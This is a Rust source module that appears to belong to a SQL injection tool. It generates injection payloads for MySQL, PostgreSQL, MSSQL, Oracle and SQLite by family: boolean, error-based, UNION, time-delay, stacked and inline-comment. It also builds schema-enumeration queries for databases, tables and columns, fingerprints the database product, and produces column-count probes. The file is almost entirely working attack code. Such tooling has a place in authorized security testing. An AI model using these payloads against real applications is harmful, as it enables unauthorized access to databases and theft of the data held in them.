//! Payload grammar — generates injection payloads from structure instead of a
//! static list, per DBMS and per risk level.
//!
//! Everything here is derived from public, well-known SQL dialect behaviour
//! (delay functions, error functions, metadata views). No target-specific data.

use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Family {
    Boolean,
    Error,
    Union,
    Stacked,
    Time,
    Inline,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Payload {
    pub family: Family,
    pub dbms: String,
    pub sql: String,
    /// Template: `{v}` stands for the original parameter value.
    pub template: String,
    pub risk: u8,
    pub needs_columns: bool,
    pub comment: String,
}

fn comment_for(dbms: &str) -> &'static str {
    match dbms {
        "mysql" | "mariadb" => "-- -",
        "mssql" => "-- -",
        "postgresql" | "postgres" => "--",
        "oracle" => "--",
        "sqlite" => "--",
        _ => "-- -",
    }
}

/// Time-delay expression per DBMS. `n` seconds.
fn delay_expr(dbms: &str, n: u32) -> Vec<String> {
    match dbms {
        "mysql" | "mariadb" => vec![
            format!("SLEEP({})", n),
            format!("BENCHMARK({},MD5('x'))", n * 500_000),
            format!("(SELECT {} FROM (SELECT SLEEP({}))t)", 1, n),
            format!("IF(1=1,SLEEP({}),0)", n),
        ],
        "postgresql" | "postgres" => vec![
            format!("pg_sleep({})", n),
            format!("1=(SELECT 1 FROM pg_sleep({}))", n),
        ],
        "mssql" => vec![
            format!("WAITFOR DELAY '0:0:{}'", n),
            format!("(SELECT 1 WHERE 1=1 AND {}>0)", n),
        ],
        "oracle" => vec![
            format!("dbms_pipe.receive_message(('a'),{})", n),
            format!("1=(CASE WHEN 1=1 THEN 1 ELSE 1/0 END)"),
        ],
        "sqlite" => vec![
            format!("randomblob({})", n * 100_000_000),
            format!("1=(SELECT 1 FROM sqlite_master WHERE 1=1 AND {}>0)", n),
        ],
        _ => vec![format!("SLEEP({})", n)],
    }
}

/// Error-based extraction expression per DBMS.
fn error_expr(dbms: &str, expr: &str) -> Vec<String> {
    match dbms {
        "mysql" | "mariadb" => vec![
            format!("extractvalue(1,concat(0x7e,({}),0x7e))", expr),
            format!("updatexml(1,concat(0x7e,({}),0x7e),1)", expr),
            format!("(SELECT 1 FROM (SELECT count(*),concat(({}),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)", expr),
            format!("exp(~({}))", expr),
        ],
        "mssql" => vec![
            format!("convert(int,({}))", expr),
            format!("cast(({}) AS int)", expr),
            format!("1=(SELECT ({}) FROM x)", expr),
        ],
        "postgresql" | "postgres" => vec![
            format!("cast(({}) AS numeric)", expr),
            format!("1=(SELECT ({}) WHERE 1=1::int)", expr),
        ],
        "oracle" => vec![
            format!("ctxsys.drithsx.sn(1,({}))", expr),
            format!("1=(SELECT upper(XMLType(chr(60)||({})||chr(62))) FROM dual)", expr),
        ],
        "sqlite" => vec![format!("1=(SELECT ({}) FROM sqlite_master WHERE 1=0)", expr)],
        _ => vec![format!("({})", expr)],
    }
}

/// Metadata query for a target: which databases/tables/columns to read.
pub fn metadata_query(kind: &str, dbms: &str, scope: &str, table: &str) -> String {
    let d = dbms.to_ascii_lowercase();
    match (kind, d.as_str()) {
        ("version", "mysql") | ("version", "mariadb") => "SELECT version()".into(),
        ("version", "postgresql") | ("version", "postgres") => "SELECT version()".into(),
        ("version", "mssql") => "SELECT @@version".into(),
        ("version", "oracle") => "SELECT banner FROM v$version WHERE rownum=1".into(),
        ("version", "sqlite") => "SELECT sqlite_version()".into(),
        ("current_db", "mysql") | ("current_db", "mariadb") => "SELECT database()".into(),
        ("current_db", "postgresql") | ("current_db", "postgres") => "SELECT current_database()".into(),
        ("current_db", "mssql") => "SELECT DB_NAME()".into(),
        ("current_db", "oracle") => "SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual".into(),
        ("current_db", "sqlite") => "SELECT 'main'".into(),
        ("user", _) => "SELECT current_user".into(),
        ("databases", "mysql") | ("databases", "mariadb") => {
            "SELECT group_concat(schema_name SEPARATOR 0x2c) FROM information_schema.schemata".into()
        }
        ("databases", "postgresql") | ("databases", _) if d.starts_with("postg") => {
            "SELECT string_agg(datname,',') FROM pg_database".into()
        }
        ("databases", "mssql") => "SELECT STRING_AGG(name,',') FROM sys.databases".into(),
        ("databases", "oracle") => {
            "SELECT LISTAGG(username,',') WITHIN GROUP (ORDER BY username) FROM all_users".into()
        }
        ("databases", "sqlite") => "SELECT group_concat(name,',') FROM pragma_database_list".into(),
        ("tables", "mysql") | ("tables", "mariadb") => format!(
            "SELECT group_concat(table_name SEPARATOR 0x2c) FROM information_schema.tables WHERE table_schema='{}'",
            scope
        ),
        ("tables", _) if d.starts_with("postg") => {
            format!("SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='{}'", scope)
        }
        ("tables", "mssql") => format!("SELECT STRING_AGG(name,',') FROM {}.sys.tables", scope),
        ("tables", "oracle") => format!(
            "SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner='{}'",
            scope
        ),
        ("tables", "sqlite") => "SELECT group_concat(name,',') FROM sqlite_master WHERE type='table'".into(),
        ("columns", "mysql") | ("columns", "mariadb") => format!(
            "SELECT group_concat(column_name SEPARATOR 0x2c) FROM information_schema.columns WHERE table_name='{}' AND table_schema='{}'",
            table, scope
        ),
        ("columns", _) if d.starts_with("postg") => format!(
            "SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='{}' AND table_schema='{}'",
            table, scope
        ),
        ("columns", "mssql") => format!(
            "SELECT STRING_AGG(name,',') FROM {}.sys.columns WHERE object_id=OBJECT_ID('{}.dbo.{}')",
            scope, scope, table
        ),
        ("columns", "oracle") => format!(
            "SELECT LISTAGG(column_name,',') WITHIN GROUP (ORDER BY column_id) FROM all_tab_columns WHERE table_name='{}'",
            table
        ),
        ("columns", "sqlite") => format!("SELECT group_concat(name,',') FROM pragma_table_info('{}')", table),
        _ => String::new(),
    }
}

/// Build the full payload set for one DBMS at a given risk level.
pub fn generate(dbms: &str, risk: u8, delay_secs: u32) -> Vec<Payload> {
    let d = dbms.to_ascii_lowercase();
    let cm = comment_for(&d).to_string();
    let mut out = Vec::new();

    // --- boolean: {v}' AND 1=1 <comment>  and  {v}' AND 1 LIKE 1 <comment>
    let bool_shapes: [(&str, &str, u8); 3] = [(" AND ", "=", 1), (" AND ", "LIKE", 1), (" OR ", "=", 2)];
    for (op, cmp, risk) in bool_shapes {
        out.push(Payload {
            family: Family::Boolean,
            dbms: d.clone(),
            sql: format!("{{v}}'{}{}1{}1{}", op, cmp, op, cm),
            template: format!("{{v}}'{}{}1{}1{}", op, cmp, op, cm),
            risk,
            needs_columns: false,
            comment: cm.clone(),
        });
    }

    // --- error-based (risk 1-2)
    for e in error_expr(&d, "SELECT version()") {
        out.push(Payload {
            family: Family::Error,
            dbms: d.clone(),
            sql: format!("{{v}}' AND {}", e),
            template: format!("{{v}}' AND {}{}", e, cm),
            risk: 2,
            needs_columns: false,
            comment: cm.clone(),
        });
    }

    // --- union (needs column count)
    let nulls = "{n}";
    out.push(Payload {
        family: Family::Union,
        dbms: d.clone(),
        sql: format!("{{v}}' UNION SELECT {}{}", nulls, cm),
        template: format!("{{v}}' UNION SELECT {}{}", nulls, cm),
        risk: 1,
        needs_columns: true,
        comment: cm.clone(),
    });
    out.push(Payload {
        family: Family::Union,
        dbms: d.clone(),
        sql: format!("{{v}}' UNION ALL SELECT {}{}", nulls, cm),
        template: format!("{{v}}' UNION ALL SELECT {}{}", nulls, cm),
        risk: 1,
        needs_columns: true,
        comment: cm.clone(),
    });
    if risk >= 2 && (d == "mysql" || d == "mariadb") {
        out.push(Payload {
            family: Family::Union,
            dbms: d.clone(),
            sql: format!("{{v}}' UNION SELECT {} INTO @a,{}", nulls, cm),
            template: format!("{{v}}' UNION SELECT {} INTO @a,{}", nulls, cm),
            risk: 2,
            needs_columns: true,
            comment: cm.clone(),
        });
    }

    // --- time-based
    for expr in delay_expr(&d, delay_secs) {
        out.push(Payload {
            family: Family::Time,
            dbms: d.clone(),
            sql: format!("{{v}}' AND {}", expr),
            template: format!("{{v}}' AND {}{}", expr, cm),
            risk: 1,
            needs_columns: false,
            comment: cm.clone(),
        });
    }

    // --- stacked queries (risk 3 only: they mutate state)
    if risk >= 3 {
        let stmts: Vec<String> = match d.as_str() {
            "mysql" | "mariadb" => vec!["SELECT SLEEP(0)".into(), "SELECT 1".into()],
            "mssql" => vec!["SELECT 1".into(), "WAITFOR DELAY '0:0:1'".into()],
            "postgresql" | "postgres" => vec!["SELECT 1".into(), "SELECT pg_sleep(0)".into()],
            _ => vec![],
        };
        for s in stmts {
            out.push(Payload {
                family: Family::Stacked,
                dbms: d.clone(),
                sql: format!("{{v}}'; {}", s),
                template: format!("{{v}}'; {}{}", s, cm),
                risk: 3,
                needs_columns: false,
                comment: cm.clone(),
            });
        }
    }

    // --- inline (MySQL executable comment trick, MSSQL FOR JSON style)
    if d == "mysql" || d == "mariadb" {
        out.push(Payload {
            family: Family::Inline,
            dbms: d.clone(),
            sql: "{v}'/*!50000UNION*//*!50000SELECT*/{n}".into(),
            template: "{v}'/*!50000UNION*//*!50000SELECT*/{n}".into(),
            risk: 2,
            needs_columns: true,
            comment: cm.clone(),
        });
    }
    if d == "mssql" {
        out.push(Payload {
            family: Family::Inline,
            dbms: d.clone(),
            sql: format!("{{v}}' AND 1=(SELECT 1{})", cm),
            template: format!("{{v}}' AND 1=(SELECT 1{})", cm),
            risk: 2,
            needs_columns: false,
            comment: cm.clone(),
        });
    }
    out
}

/// Detect the DBMS from a banner/version string or error text.
pub fn fingerprint_dbms(haystack: &str) -> Option<(String, String)> {
    let h = haystack.to_ascii_lowercase();
    let table: &[(&str, &str)] = &[
        ("mariadb", "MariaDB"),
        ("mysql", "MySQL"),
        ("postgresql", "PostgreSQL"),
        ("microsoft sql server", "MSSQL"),
        ("oracle", "Oracle"),
        ("sqlite", "SQLite"),
        ("db2", "DB2"),
        ("firebird", "Firebird"),
        ("sybase", "Sybase"),
        ("informix", "Informix"),
    ];
    for (needle, name) in table {
        if h.contains(needle) {
            // crude version extraction: first x.y(.z) after the needle
            let mut ver = String::new();
            if let Some(pos) = h.find(needle) {
                for ch in h[pos..].chars() {
                    if ch.is_ascii_digit() || ch == '.' {
                        ver.push(ch);
                    } else if !ver.is_empty() {
                        break;
                    }
                }
            }
            return Some((name.to_string(), ver.trim_end_matches('.').to_string()));
        }
    }
    None
}

/// ORDER BY column-count ladder, dialect aware.
pub fn order_by_ladder(max: usize) -> Vec<String> {
    (1..=max).map(|n| format!("ORDER BY {}", n)).collect()
}

/// Build a UNION column list of `n` NULLs with a marker in position `marker`.
pub fn union_nulls(n: usize, marker_col: Option<(usize, &str)>) -> String {
    (0..n)
        .map(|i| match marker_col {
            Some((idx, token)) if idx == i => format!("'{}'", token),
            _ => "NULL".to_string(),
        })
        .collect::<Vec<_>>()
        .join(",")
}
